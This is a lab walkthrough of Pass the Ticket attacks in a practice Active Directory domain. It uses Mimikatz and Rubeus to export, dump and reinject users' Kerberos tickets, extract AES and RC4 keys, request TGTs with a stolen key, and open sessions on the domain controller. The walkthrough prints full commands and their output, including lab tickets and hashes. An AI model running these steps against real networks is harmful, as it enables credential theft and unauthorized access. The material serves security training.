## Pass the Ticket (PtT) from Windows

1. connect to the target machine using rdp.

```
xfreerdp /v:$target_ip /u:Administrator /p:'AnotherC0mpl3xP4$$'
```

<p align="center">
  <img src="screenshots/ptt-rdp.png" alt="ptt-rdp.png" width="1000">
</p>

2. go to the tools directory.

```
PS C:\Users\Administrator> cd C:\Tools
```

output:
```
PS C:\Tools> 
```

---

### Mimikatz (run as Administrator)

3. launch mimikatz.

```
PS C:\Tools> .\mimikatz.exe
```

output:
```
  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz #
```

4. enable debug privilege.

```
mimikatz # privilege::debug
```

output:
```
Privilege '20' OK
```

5. export named user tgt's.

```
mimikatz # sekurlsa::tickets /export
```

6. identify named user tgt's.

```
PS C:\Tools> ls
```

output:
```
...

-a----        12/7/2026   9:57 AM           1703 [0;3e4]-0-0-40a50000-MS01$@DNS-dc01.inlanefreight.htb.kirbi
-a----        12/7/2026   9:57 AM           1705 [0;3e4]-0-1-40a50000-MS01$@cifs-DC01.inlanefreight.htb.kirbi
-a----        12/7/2026   9:57 AM           1633 [0;3e4]-2-0-60a10000-MS01$@krbtgt-INLANEFREIGHT.HTB.kirbi
-a----        12/7/2026   9:57 AM           1633 [0;3e4]-2-1-40e10000-MS01$@krbtgt-INLANEFREIGHT.HTB.kirbi
-a----        12/7/2026   9:57 AM           1743 [0;3e7]-0-0-40a50000-MS01$@cifs-DC01.inlanefreight.htb.kirbi
-a----        12/7/2026   9:57 AM           1659 [0;3e7]-0-1-40a50000.kirbi
-a----        12/7/2026   9:57 AM           1705 [0;3e7]-0-2-40a50000-MS01$@LDAP-DC01.inlanefreight.htb.kirbi
-a----        12/7/2026   9:57 AM           1743 [0;3e7]-0-3-40a50000-MS01$@ldap-DC01.inlanefreight.htb.kirbi
-a----        12/7/2026   9:57 AM           1633 [0;3e7]-2-0-60a10000-MS01$@krbtgt-INLANEFREIGHT.HTB.kirbi
-a----        12/7/2026   9:57 AM           1633 [0;3e7]-2-1-40e10000-MS01$@krbtgt-INLANEFREIGHT.HTB.kirbi
-a----        12/7/2026   9:57 AM           1641 [0;58cb1]-2-0-40e10000-julio@krbtgt-INLANEFREIGHT.HTB.kirbi
-a----        12/7/2026   9:57 AM           1623 [0;59670]-2-0-40e10000-john@krbtgt-INLANEFREIGHT.HTB.kirbi
-a----        12/7/2026   9:57 AM           1633 [0;59fad]-2-0-40e10000-david@krbtgt-INLANEFREIGHT.HTB.kirbi
```

look for `krbtgt` in the filename, which are:

```
1641 [0;58cb1]-2-0-40e10000-julio@krbtgt-INLANEFREIGHT.HTB.kirbi

1623 [0;59670]-2-0-40e10000-john@krbtgt-INLANEFREIGHT.HTB.kirbi

1633 [0;59fad]-2-0-40e10000-david@krbtgt-INLANEFREIGHT.HTB.kirbi
```

these tickets can potentially be reused through pass the ticket.

### Rubeus (run as Administrator)

7. dump the kerberos tickets and save the output to a file called `tickets.txt`.

```
PS C:\Tools> .\Rubeus.exe dump /nowrap /consoleoutfile:C:\Tools\tickets.txt
```

`/nowrap` - prevents base64-encoded ticket data from being split across multiple lines, making it easier to copy and reuse.

output:
```
   ______        _                      
  (_____ \      | |                     
   _____) )_   _| |__  _____ _   _  ___ 
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.1.2 


Action: Dump Kerberos Ticket Data (All Users)

[*] Current LUID    : 0xac914

  UserName                 : david
  Domain                   : INLANEFREIGHT
  LogonId                  : 0x59fad
  UserSID                  : S-1-5-21-3325992272-2815718403-617452758-1107
  AuthenticationPackage    : Kerberos
  LogonType                : Service
  LogonTime                : 12/7/2026 9:43:46 AM
  LogonServer              : DC01
  LogonServerDNSDomain     : INLANEFREIGHT.HTB
  UserPrincipalName        : david@inlanefreight.htb


    ServiceName              :  krbtgt/INLANEFREIGHT.HTB
    ServiceRealm             :  INLANEFREIGHT.HTB
    UserName                 :  david
    UserRealm                :  INLANEFREIGHT.HTB
    StartTime                :  12/7/2026 9:43:08 AM
    EndTime                  :  12/7/2026 7:43:08 PM
    RenewTill                :  12/14/2026 9:43:08 AM
    Flags                    :  name_canonicalize, pre_authent, initial, renewable, forwardable
    KeyType                  :  aes256_cts_hmac_sha1
    Base64(key)              :  pq1ajERkIypCrVvXgcEkKIXn4QH7W6yn4XdQl4GiyY4=
    Base64EncodedTicket   :

      doIFsjCCBa6gAwIBBaEDAgEWooIEqzCCBKdhggSjMIIEn6ADAgEFoRMbEUlOTEFORUZSRUlHSFQuSFRCoiYwJKADAgECoR0wGxsGa3JidGd0GxFJTkxBTkVGUkVJR0hULkhUQqOCBFkwggRVoAMCARKhAwIBAqKCBEcEggRD0WKpPaLCAxjKsgFIATUWscOvX7JLldElcqRVbdj8zQtY0LNg3KjXhMNV0k/obbkapnsy2YSDwwA6hOXipOluLFxk7Jg+v1rBk33dGkaB4Qh3vPCUgRZ/tsVZTGmfua5ykT2WVHIexAepfSH7AdgVfN5P8cp0RsqgAifZp8krYV9R4gUyQtbtY/iFkHkJuXN2ysatk8phIWtmieFDbf6c4Ev1bBhFPArYasWfck/VFgkTOwWyIPG8hadsF11GOcyq6cI7BIBhIoCOljziRaMSS0FUcEDlRqDbbUlYOBqhEaCf6Ji/S+7xI3z1m5oz1d+22Q1N5YpyJHZEC4bvHjtsGBTxunHiLE6gITCG+9N2Isa5Jt7NRzamKbX8okUFjOqP1MKY+7GK5Uzjb+l8q8gGAhCZpkSQ3OAx2VIp1iB9uW/n28HHi+yVR4PkVOyuz9vwUe8fJKWvg+19DDTy7TDheAVb3CBN0IIv7Np5sHokm4mebCWKFZqeV/xIsNwJEZtOrM8fxu2AG7sLZgRstRxaG1iwb80aLstqZ+99Tj1+1aGuSO4cSBaVPFLscIcoS/IE4+KgcMggixQWvh17YyOlsgC0o3iBxH9Td5GFcCk+OI8HpVxkDdC8pIYGe+3FJlVyFb7JRSTYGbDY5bwPnyfM4ToXzMExFGZXxH/v5czrx+IIF8TB9NVCZCiaODP8LlVV4wzjr/r3QzqA1QFc1F3e2AbsxZyFcFmRU4mxI94KvitE8v8D/p1fmzCESdzx5fMp7g2paQx9ClrmyRt8DaNrfVBD21V5aTDX4//cf62OsWGAf8qJByqRQcl8LChgEmV5LBtAzjVJgOYWTtjNeiUl3tNn9gg6a1KI7WqwFpl3xJMFztM+mh/OLqKV6ZbzYRVx/Cv/IhmfZXISb43+nlGBViOCbD8sncpfpGdgZZeHzzba5Cnad5BziNxpP9XTh0qgTw0iHP8Pqre4hN76hyE1mSjrS/c4LquNB/gRvYOiwkyQ6GsUIKQ0RUMHEr2BFSNMb9orT4/rSOBcUL7LOAeXuUIUr3fddROyzhbN/6j/gacfJHE1Ieh2ZCa3nkDE27E8GJZieZv7uO3C8MGIksIWrhwYcpPt271YfauzXgZ1a0HZcaaIr6IGcz7Bwwxsd6j5z+sJ0/ZRVq5+nJCWfuYcKV36I//zVdlXx7fcXB8FthjUV6XcJyoqIYAmj+wgM7eS4ueDRclQoA9Xqv8skcsAgx8upOTk0sn0Onq1vplqlB4Ry9ZLMtStG0GUgxkRc0FwY+mX0xwUbkVl96/Ilo1jbAuORx6b5JyzWpbyS/5JeUH4EVD/BxjKrDqnYKxUKBhC7naUV0uBxLJGrVn+HXV9igPk/DOdNX0oWC3WyX3YGl47DXsoxF9bPL7r1t7jTJ3McTbqb0Ikku1cgJG26M940pTq7UHI4P910/GDYtrN/jh+6l+jgfIwge+gAwIBAKKB5wSB5H2B4TCB3qCB2zCB2DCB1aArMCmgAwIBEqEiBCCmrVqMRGQjKkKtW9eBwSQohefhAftbrKfhd1CXgaLJjqETGxFJTkxBTkVGUkVJR0hULkhUQqISMBCgAwIBAaEJMAcbBWRhdmlkowcDBQBA4QAApREYDzIwMjYxMjA3MTU0MzA4WqYRGA8yMDI2MTIwODAxNDMwOFqnERgPMjAyNjEyMTQxNTQzMDhaqBMbEUlOTEFORUZSRUlHSFQuSFRCqSYwJKADAgECoR0wGxsGa3JidGd0GxFJTkxBTkVGUkVJR0hULkhUQg==

  UserName                 : john
  Domain                   : INLANEFREIGHT
  LogonId                  : 0x59670
  UserSID                  : S-1-5-21-3325992272-2815718403-617452758-1108
  AuthenticationPackage    : Kerberos
  LogonType                : Service
  LogonTime                : 12/7/2026 9:43:46 AM
  LogonServer              : DC01
  LogonServerDNSDomain     : INLANEFREIGHT.HTB
  UserPrincipalName        : john@inlanefreight.htb


    ServiceName              :  krbtgt/INLANEFREIGHT.HTB
    ServiceRealm             :  INLANEFREIGHT.HTB
    UserName                 :  john
    UserRealm                :  INLANEFREIGHT.HTB
    StartTime                :  12/7/2026 9:43:08 AM
    EndTime                  :  12/7/2026 7:43:08 PM
    RenewTill                :  12/14/2026 9:43:08 AM
    Flags                    :  name_canonicalize, pre_authent, initial, renewable, forwardable
    KeyType                  :  aes256_cts_hmac_sha1
    Base64(key)              :  Vnbr3RyVKHErNfHGDG2smgdhgz3jLowqxmpFH0Xpy0Y=
    Base64EncodedTicket   :

      doIFqDCCBaSgAwIBBaEDAgEWooIEojCCBJ5hggSaMIIElqADAgEFoRMbEUlOTEFORUZSRUlHSFQuSFRCoiYwJKADAgECoR0wGxsGa3JidGd0GxFJTkxBTkVGUkVJR0hULkhUQqOCBFAwggRMoAMCARKhAwIBAqKCBD4EggQ6WeZgkJ21zWkYL1AfiJEKMTDOQvnc0jMsspijJkYD2+CVgqlMnxLM8PIeD17lY9TRfWysmXDizZFmExNn+g1NWXwWJJuhk7thhQhACeBW/n9bxXyX1Bnmpo/0dTDiuc/7BhXJs7kqXnhYEkzMXCpGlCTq3vcStAyKHtc2lPx4OSuwJ1krUitntBibKRpMMw62hHS8pncwrlPhje0Sce+j+KDejLBbcxY+hwHekSUa0wKec1NLP/LwXxPbS8aCsnfM/YpKsuBVNoKrcx+VFGDJPPTB5sSQ5Z14YagH5NfWUm70PLR7sxzW96HX1Fc83Hkfs1CLUmPW9Jm6vX5BL5YZuJ1cd+7ZT3tM5O2cz8v3/wqSUY7DubrgC93XZAR4bM8Da0tc4Lh/LeHFpCv54xVCXv+cldF5xw2UJJ4HcVk73bvg2XIqXDMUY0a+O9AAQ9PJwL0tc7wRS6RsQwQsL7A4Z1bMVKLC/2x36Pwx9B4edyG2gB3mKHk6myZnPezMDT29vHeP2youvY/rDV1Hx4fYVNFHvUkYx64OU83IyGZ1BqFgeLnnEwwdrf++yF74dUiKAc6Hg7kvez0EKDQUPKF62MRJ+WBGsxRTLWdVFvvJQFIUpsP64fxPILii3b8s8F5St8wp/KepwiZTiZh2s8Blc+NMwAcGZUwNwRva1uquZPDm5OeaF7jF3U1LaXlxqe0mnp8ycZO+cElI9qk05UYy5VQh7imxqPmvy0fsVuR+YXauFQiND0shaqX1ELRpeK5FPWdJdMm72tAgmQVIXBZkSb179WCZKn2PkdwdHt1CMqEaHN6fRvRoi4whv7nFVhYb0vycq907mS4mPKah/XDu3eB0qQVmCvg56dvvDoP1Ji2mGBKlneI8P+OFq3hSR2AxmPXM0Y7jszQtb4DYivKIan/Oq5sHuO03sD4wWKkVIvP0tLwH8R6T4GmM/pBrUPl68q3dFoWqrqlzEGkEfX1rV7g87qVYO6HeXsV2K0tzdNmLi4qkRW7xDOMssx+xzaWQVzhXDumXin3/MG9S22EMh3FIJyi+duQ7FI4Z3nw2xkmob5zNljZJ31/G9v+ykKaR9FeN7Q6O03SEqPN2l8JlLEoFJ+snumvoHws60FT2p03yOMVdkQL+UZIU4TAi0vRGX8M9fbg9dpJ8mEVlxOilJ/zLnJDLJPgnOuk06OYF3+4g3mZ3n9f6OZ2MgeVU41z8L1qtQXej/zLApxBg/QMk5TIbFOq7/ZFFlbnLRJyezzz9A1mgKmvBoXOfKMBBwzl/HwgujI+tfjDvug3cnsf7BNi1Wuz0npuDDgdraD7FXO65YkOOHVkefiTaCnkP3eeHgknLPiFXJ6NL/oD+Q+GBdzBDtEo797JbhmNg1fIk++GQF8iTxSMg7gntvLMXHW26MKShDU1whpItwztNv2EWBOlD1OyMjk1l54+jgfEwge6gAwIBAKKB5gSB432B4DCB3aCB2jCB1zCB1KArMCmgAwIBEqEiBCBWduvdHJUocSs18cYMbayaB2GDPeMujCrGakUfRenLRqETGxFJTkxBTkVGUkVJR0hULkhUQqIRMA+gAwIBAaEIMAYbBGpvaG6jBwMFAEDhAAClERgPMjAyNjEyMDcxNTQzMDhaphEYDzIwMjYxMjA4MDE0MzA4WqcRGA8yMDI2MTIxNDE1NDMwOFqoExsRSU5MQU5FRlJFSUdIVC5IVEKpJjAkoAMCAQKhHTAbGwZrcmJ0Z3QbEUlOTEFORUZSRUlHSFQuSFRC

  UserName                 : julio
  Domain                   : INLANEFREIGHT
  LogonId                  : 0x58cb1
  UserSID                  : S-1-5-21-3325992272-2815718403-617452758-1106
  AuthenticationPackage    : Kerberos
  LogonType                : Service
  LogonTime                : 12/7/2026 9:43:45 AM
  LogonServer              : DC01
  LogonServerDNSDomain     : INLANEFREIGHT.HTB
  UserPrincipalName        : julio@inlanefreight.htb


    ServiceName              :  krbtgt/INLANEFREIGHT.HTB
    ServiceRealm             :  INLANEFREIGHT.HTB
    UserName                 :  julio
    UserRealm                :  INLANEFREIGHT.HTB
    StartTime                :  12/7/2026 9:43:08 AM
    EndTime                  :  12/7/2026 7:43:08 PM
    RenewTill                :  12/14/2026 9:43:08 AM
    Flags                    :  name_canonicalize, pre_authent, initial, renewable, forwardable
    KeyType                  :  aes256_cts_hmac_sha1
    Base64(key)              :  FYGGuXMwYaq+QsggP0IIwmCSI7QIoTzO1IUtm2IBuCE=
    Base64EncodedTicket   :

      doIFujCCBbagAwIBBaEDAgEWooIEszCCBK9hggSrMIIEp6ADAgEFoRMbEUlOTEFORUZSRUlHSFQuSFRCoiYwJKADAgECoR0wGxsGa3JidGd0GxFJTkxBTkVGUkVJR0hULkhUQqOCBGEwggRdoAMCARKhAwIBAqKCBE8EggRLTYvLPlNokhDxXIL7U9NBOXp2NDOjWN49Kt1ZheAP6F3zFDeTZBzrl+Rd3akaBrkyDM1Y2pMgsEGlpuGfdVZfTfYABmtCEZoW9NVvlN/S5ITIp/x+3GklFC5k9LpM6+bQ1WLVnyGwh3XQ2NUoC+qWoNCTf+wZH7XliVryOcv6gYLaHnnmmxRZglqDmlrQddAlElsVzP+c5rby9qeCZO4XO6l3KB3YTPuGwQwuzc4mDLj3zVS28wClsBo6V2V3PXWGGIAhB7fICeE1N2JGWCpBxgk0Q23D1j9H+0psIczEr5Jvo3xBdzh4H9HyfMLbbUyrbXz8wPMr9KZXbZL6Aa83NXQHw7KsQ7/ayg2GhlSpuyt6kAehLd9Lo3uWEQD8byLXNOZokO8nPws2XD08O4rhBEFYmNH2bb47Gt3HrYvpJA3qEAhvg6a4x2pvUDPTAm9lUJ2gdQHOWkGONvx0agx5L2dJsRkfppQ8OPRTYYgOKmOIgd+d1luYjqJUTPnyot0UZVJD18BqekXbemEFNPPZoc9ZcgTjwPa9nGtyjE62oEEznXRTisOgmnCaRlAZDej2tPowAEqw5Fo2/P6nuwxa8xg2l43mHQ2Zt7oV99deyM0Xg2xKbtuln5I1nPeP+C3Pz675twcmRcR+1EecngEd7Z5LFYozi55lefeYTlhea4lwa6alEnwe8L51+zp/3pcv3il3e3w7ZWHnsyDHDl4mcGER1ail7L5tpX7bP2UxI8KXj9sQk1gbCzy3mpXMFlVdXlZo3no6aKzKB9DPyxy7+k7Y0NUtRrT6T75aEj4jYGrSs9WarlaU3Wngh2YC9P3NvEVGDbF1jn0Md9jroDFNatk0bt8oOYjNscyuR4xOy1FzCwhYl7qNHtXfexXyENKfDARex/g/piOYl16Onz74L9tR16NE2uTXSjyLv6v3oHsnUvo/NDh0fArSnG7ng5qf0bvnspObYjewRlgDOyZhvz6ryWTOkBKLV/NapHLA5Sf5kR59ncbX8T3sO88VfwjYQCBzTWnfu1sKfz2QI3S3M0dpprA5D7Tt2N7dDJL7A7lc+8qLXUUUyZSJIzKXEUQJLp+oiHGPEbXwUYgrF9Y1tkDHqiSUKMtT718h+R8Y4FPxz3pQ5xQtj0qYxhwZyp+cJVIUfSgyZ8lMsHmPdX4KfCMclfIl1V89yB98654VbxJEhBmxBGirEqlvdKfKtv8LZ0o1xk1foGgRwmbB4J0tCMPId5akGaN9uHYT6PkpPvDyyECABqzBAXjklOH0crDDQb36SveSbuUjNTMqZdx57yR0nofzdvg/kpzeGUgVRADiVAIz8kp4d+AXIjZVpD+DKb9YlETxZ1uGOI+ie1giadSCIoOWw0r57YfD/k2D0d9SwaYTTSievFau52ooxXslk/5Mfmw9NWs1fvENVsBxER5/yOBT8IQXvtuwLeC3rr08533HcT7VdK5JU6OB8jCB76ADAgEAooHnBIHkfYHhMIHeoIHbMIHYMIHVoCswKaADAgESoSIEIBWBhrlzMGGqvkLIID9CCMJgkiO0CKE8ztSFLZtiAbghoRMbEUlOTEFORUZSRUlHSFQuSFRCohIwEKADAgEBoQkwBxsFanVsaW+jBwMFAEDhAAClERgPMjAyNjEyMDcxNTQzMDhaphEYDzIwMjYxMjA4MDE0MzA4WqcRGA8yMDI2MTIxNDE1NDMwOFqoExsRSU5MQU5FRlJFSUdIVC5IVEKpJjAkoAMCAQKhHTAbGwZrcmJ0Z3QbEUlOTEFORUZSRUlHSFQuSFRC

...
```

---

### Mimikatz

8. enable debug privilege.

```
mimikatz # privilege::debug
```

output:
```
Privilege '20' OK
```

9. import john's ticket

```
mimikatz # kerberos::ptt "C:\tools\tickets\[0;59670]-2-0-40e10000-john@krbtgt-INLANEFREIGHT.HTB.kirbi"
```

output:
```
* File: 'C:\tools\tickets\[0;59670]-2-0-40e10000-john@krbtgt-INLANEFREIGHT.HTB.kirbi': OK
```

10. launch a command prompt window with the imported ticket from mimikatz.

```
mimikatz # misc::cmd
```

output:
```
Patch OK for 'cmd.exe' from 'DisableCMD' to 'KiwiAndCMD' @ 00007FF648E543B8
```

this will launch a cmd instance.

11. on the new command prompt window, read `john.txt`.

```
C:\Tools>type \\DC01.inlanefreight.htb\john\john.txt
```

### Rubeus

12. import ticket from mimikatz export.

```
PS C:\Tools\tickets> ..\Rubeus.exe ptt '/ticket:[0;59670]-2-0-40e10000-john@krbtgt-INLANEFREIGHT.HTB.kirbi'
```

output:
```
   ______        _
  (_____ \      | |
   _____) )_   _| |__  _____ _   _  ___
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.1.2


[*] Action: Import Ticket
[+] Ticket successfully imported!
```

13. use the base64 string to perform pass the ticket.

```
.\Rubeus.exe ptt /ticket:doIFsjCCBa6gAwIBBaEDAgEWooIEqzCCBKdhggSjMIIEn6ADAgEFoRMbEUlOTEFORUZSRUlHSFQuSFRCoiYwJKADAgECoR0wGxsGa3JidGd0GxFJTkxBTkVGUkVJR0hULkhUQqOCBFkwggRVoAMCARKhAwIBAqKCBEcEggRD0WKpPaLCAxjKsgFIATUWscOvX7JLldElcqRVbdj8zQtY0LNg3KjXhMNV0k/obbkapnsy2YSDwwA6hOXipOluLFxk7Jg+v1rBk33dGkaB4Qh3vPCUgRZ/tsVZTGmfua5ykT2WVHIexAepfSH7AdgVfN5P8cp0RsqgAifZp8krYV9R4gUyQtbtY/iFkHkJuXN2ysatk8phIWtmieFDbf6c4Ev1bBhFPArYasWfck/VFgkTOwWyIPG8hadsF11GOcyq6cI7BIBhIoCOljziRaMSS0FUcEDlRqDbbUlYOBqhEaCf6Ji/S+7xI3z1m5oz1d+22Q1N5YpyJHZEC4bvHjtsGBTxunHiLE6gITCG+9N2Isa5Jt7NRzamKbX8okUFjOqP1MKY+7GK5Uzjb+l8q8gGAhCZpkSQ3OAx2VIp1iB9uW/n28HHi+yVR4PkVOyuz9vwUe8fJKWvg+19DDTy7TDheAVb3CBN0IIv7Np5sHokm4mebCWKFZqeV/xIsNwJEZtOrM8fxu2AG7sLZgRstRxaG1iwb80aLstqZ+99Tj1+1aGuSO4cSBaVPFLscIcoS/IE4+KgcMggixQWvh17YyOlsgC0o3iBxH9Td5GFcCk+OI8HpVxkDdC8pIYGe+3FJlVyFb7JRSTYGbDY5bwPnyfM4ToXzMExFGZXxH/v5czrx+IIF8TB9NVCZCiaODP8LlVV4wzjr/r3QzqA1QFc1F3e2AbsxZyFcFmRU4mxI94KvitE8v8D/p1fmzCESdzx5fMp7g2paQx9ClrmyRt8DaNrfVBD21V5aTDX4//cf62OsWGAf8qJByqRQcl8LChgEmV5LBtAzjVJgOYWTtjNeiUl3tNn9gg6a1KI7WqwFpl3xJMFztM+mh/OLqKV6ZbzYRVx/Cv/IhmfZXISb43+nlGBViOCbD8sncpfpGdgZZeHzzba5Cnad5BziNxpP9XTh0qgTw0iHP8Pqre4hN76hyE1mSjrS/c4LquNB/gRvYOiwkyQ6GsUIKQ0RUMHEr2BFSNMb9orT4/rSOBcUL7LOAeXuUIUr3fddROyzhbN/6j/gacfJHE1Ieh2ZCa3nkDE27E8GJZieZv7uO3C8MGIksIWrhwYcpPt271YfauzXgZ1a0HZcaaIr6IGcz7Bwwxsd6j5z+sJ0/ZRVq5+nJCWfuYcKV36I//zVdlXx7fcXB8FthjUV6XcJyoqIYAmj+wgM7eS4ueDRclQoA9Xqv8skcsAgx8upOTk0sn0Onq1vplqlB4Ry9ZLMtStG0GUgxkRc0FwY+mX0xwUbkVl96/Ilo1jbAuORx6b5JyzWpbyS/5JeUH4EVD/BxjKrDqnYKxUKBhC7naUV0uBxLJGrVn+HXV9igPk/DOdNX0oWC3WyX3YGl47DXsoxF9bPL7r1t7jTJ3McTbqb0Ikku1cgJG26M940pTq7UHI4P910/GDYtrN/jh+6l+jgfIwge+gAwIBAKKB5wSB5H2B4TCB3qCB2zCB2DCB1aArMCmgAwIBEqEiBCCmrVqMRGQjKkKtW9eBwSQohefhAftbrKfhd1CXgaLJjqETGxFJTkxBTkVGUkVJR0hULkhUQqISMBCgAwIBAaEJMAcbBWRhdmlkowcDBQBA4QAApREYDzIwMjYxMjA3MTU0MzA4WqYRGA8yMDI2MTIwODAxNDMwOFqnERgPMjAyNjEyMTQxNTQzMDhaqBMbEUlOTEFORUZSRUlHSFQuSFRCqSYwJKADAgECoR0wGxsGa3JidGd0GxFJTkxBTkVGUkVJR0hULkhUQg==
```

output:
```
   ______        _
  (_____ \      | |
   _____) )_   _| |__  _____ _   _  ___
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.1.2


[*] Action: Import Ticket
[+] Ticket successfully imported!
```

---

### Mimikatz .kirbi file

14. enable debug privilege.

```
mimikatz # privilege::debug
```

output:
```
Privilege '20' OK
```

15. import john's tgt.

```
mimikatz # kerberos::ptt "C:\tools\tickets\[0;59670]-2-0-40e10000-john@krbtgt-INLANEFREIGHT.HTB.kirbi"
```

output:
```
* File: 'C:\tools\tickets\[0;59670]-2-0-40e10000-john@krbtgt-INLANEFREIGHT.HTB.kirbi': OK
```

16. powershell remote to `DC01` with john's kerberos authentication.

```
PS C:\Tools> Enter-PSSession -ComputerName DC01
```

output:
```
[DC01]: PS C:\Users\john\Documents> 
```

17. read `john.txt`.

```
[DC01]: PS C:\Users\john\Documents> type C:\john\john.txt
```

### Mimikatz kerberos keys + Rubeus

18. enable debug privilege.

```
mimikatz # privilege::debug
```

output:
```
Privilege '20' OK
```

19. print kerberos keys.

```
mimikatz # sekurlsa::ekeys
```

output:
```
...

Authentication Id : 0 ; 521007 (00000000:0007f32f)
Session           : Service from 0
User Name         : john
Domain            : INLANEFREIGHT
Logon Server      : DC01
Logon Time        : 12/7/2026 11:44:25 AM
SID               : S-1-5-21-3325992272-2815718403-617452758-1108

         * Username : john
         * Domain   : INLANEFREIGHT.HTB
         * Password : (null)
         * Key List :
           aes256_hmac       9279bcbd40db957a0ed0d3856b2e67f9bb58e6dc7fc07207d0763ce2713f11dc
           rc4_hmac_nt       c4b0e1b10c7ce2c4723b4e2407ef81a2
           rc4_hmac_old      c4b0e1b10c7ce2c4723b4e2407ef81a2
           rc4_md4           c4b0e1b10c7ce2c4723b4e2407ef81a2
           rc4_hmac_nt_exp   c4b0e1b10c7ce2c4723b4e2407ef81a2
           rc4_hmac_old_exp  c4b0e1b10c7ce2c4723b4e2407ef81a2
           
```

20. create a sacrificial process with rubeus.

```
PS C:\tools> .\Rubeus.exe createnetonly /program:"C:\Windows\System32\cmd.exe" /show
```

output:
```
   ______        _
  (_____ \      | |
   _____) )_   _| |__  _____ _   _  ___
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.1.2


[*] Action: Create Process (/netonly)


[*] Using random username and password.

[*] Showing process : True
[*] Username        : IZ6MH8WF
[*] Domain          : QL0CO30C
[*] Password        : 2UKKAUUN
[+] Process         : 'C:\Windows\System32\cmd.exe' successfully created with LOGON_TYPE = 9
[+] ProcessID       : 2684
[+] LUID            : 0xe43cb
```

this will open a new cmd window.

21. use john's aes256 kerberos key to obtain a tgt and automatically inject it into the current windows session.

```
C:\tools>.\Rubeus.exe asktgt /user:john /domain:inlanefreight.htb /aes256:9279bcbd40db957a0ed0d3856b2e67f9bb58e6dc7fc07207d0763ce2713f11dc /ptt
```

output:
```
   ______        _
  (_____ \      | |
   _____) )_   _| |__  _____ _   _  ___
  |  __  /| | | |  _ \| ___ | | | |/___)
  | |  \ \| |_| | |_) ) ____| |_| |___ |
  |_|   |_|____/|____/|_____)____/(___/

  v2.1.2

[*] Action: Ask TGT

[*] Using aes256_cts_hmac_sha1 hash: 9279bcbd40db957a0ed0d3856b2e67f9bb58e6dc7fc07207d0763ce2713f11dc
[*] Building AS-REQ (w/ preauth) for: 'inlanefreight.htb\john'
[*] Using domain controller: 172.16.1.10:88
[+] TGT request successful!
[*] base64(ticket.kirbi):

      doIFqDCCBaSgAwIBBaEDAgEWooIEojCCBJ5hggSaMIIElqADAgEFoRMbEUlOTEFORUZSRUlHSFQuSFRC
      oiYwJKADAgECoR0wGxsGa3JidGd0GxFpbmxhbmVmcmVpZ2h0Lmh0YqOCBFAwggRMoAMCARKhAwIBAqKC
      BD4EggQ600SbYSLI6m9rEhn5AAfeTUsbreM+dIBycrX+d/+PVFUQp0LZnNK0IJpLPTpjB5fyUqMV1nnD
      wgWbXoyBfN9/mmTO1wRYZsUnY7BcyJMKx77BnPysjraolPmqjMFX+juJlXxUJihLoNgGwu7Kk2wFFB25
      wocusVu+s1gxD+z5SWEUn6nG3SP9Og/6yubyUCJRS4G4XsHP5ACA8+jEFeSkuMviOsiR/2mZln9t8j7y
      SRzImwuSYZQkCax0zB0ymVWYfN5Q8MkOH23L/HAk5xtFT8SWB0HSNmWzsWNaTgR2q3unygP/uCG/fhie
      uw3eXfgljlHvRVyTazUoCV8I+b9XdVP1hhyLIYu5xdkKpRkUHpT3yqnalWr1AfheiPVc1dIq4fkUQokz
      CuleieYA/0DJHXyWdDi0scF9hh/4GVvrgud3oMv9Ey3EjGVPL1fvTK/zRRROaNpiMFFcMzfX8qstkNV9
      2pw7Vs2wctjPluf/IOUD4v7c2EvH2xMS1P9CjsGiBlCiDytAFeB2OcJd4PL2QqvJPxgOCETt9w3eW22H
      HBLLhwlrUPs92Ozr2mlt4e6ACyJHODkEqha9nuEHVP6nIigZJX6Sxr4Exop/2F8/hQxzeaPep1mrCJ8k
      8DEGAMfPxBuCON+JftK0qt0NakrlkCYutBu7/5o4q7RNFbMmh1fksoXKh8iFmaB5aqXYJJBtOwDLZBHe
      zTUW2t20ZKPjhDMIemuDAAGj7vah/zc46yNfIq6zce+6tf3OOwoWDbomNeY507zsrtA94mGswsB44g1h
      b6NWbXlaEVChFoVwTl8NgBHCV4S4Vmffrq4pz9UkNAHwTJjvwSyPfO/G5/Cu0OzABrHPhdqpbwcOVDYT
      GGSqZ31fTauytFjJxFqOMqVyNyZFMygRnEzcrKsHTG3Z1gvXSniyr1VVz7NY0ObQBz5RB7SQvjqQ+G4f
      f1u30GKZVV0hyPb2wiZDcuHaTqe0N6U7RG9LJd3892A9mDl9ji+2WxcoJMqBtLXNjgjS6aIyKdbR1K4n
      VCtwB7u6vFX9Qo7k7idCbeZE52vV0bzQE/T94zYnFOjbwyUn4pkrS2Zgiwrqc+onrO1sjUWuDgEhdPX8
      tIgExspmWBNOIAm7fqNKW44QK7UpYcGUcFFFfvrTWUlxxsPm+Fd1NBegzj81WNGot7Fpvsa6Kb3HGCUn
      zAeNxs35f4MNx2lOwIJd3C+5KGIrQFkYP1GRZaCHDjcbDgFCISsxhFP222C8IZohqFd5ngbM2FKV22Ps
      R2RjFN7ZZRiF6MbeUebUS7J2MGyyVXUsGkur7Yo30ONzLeFehXK7d6t+1EFLGTq3fDkIlknPvdhJgY7a
      89DBqjK8akvXaLyuB12I3LxAa0sn4qJKlDbzDUUfv8ZjshSAykFa8oz9M7YPl6q8FWkyFXuBtR64bgrL
      XJP0qfm4M+ujgfEwge6gAwIBAKKB5gSB432B4DCB3aCB2jCB1zCB1KArMCmgAwIBEqEiBCAenJUyIThw
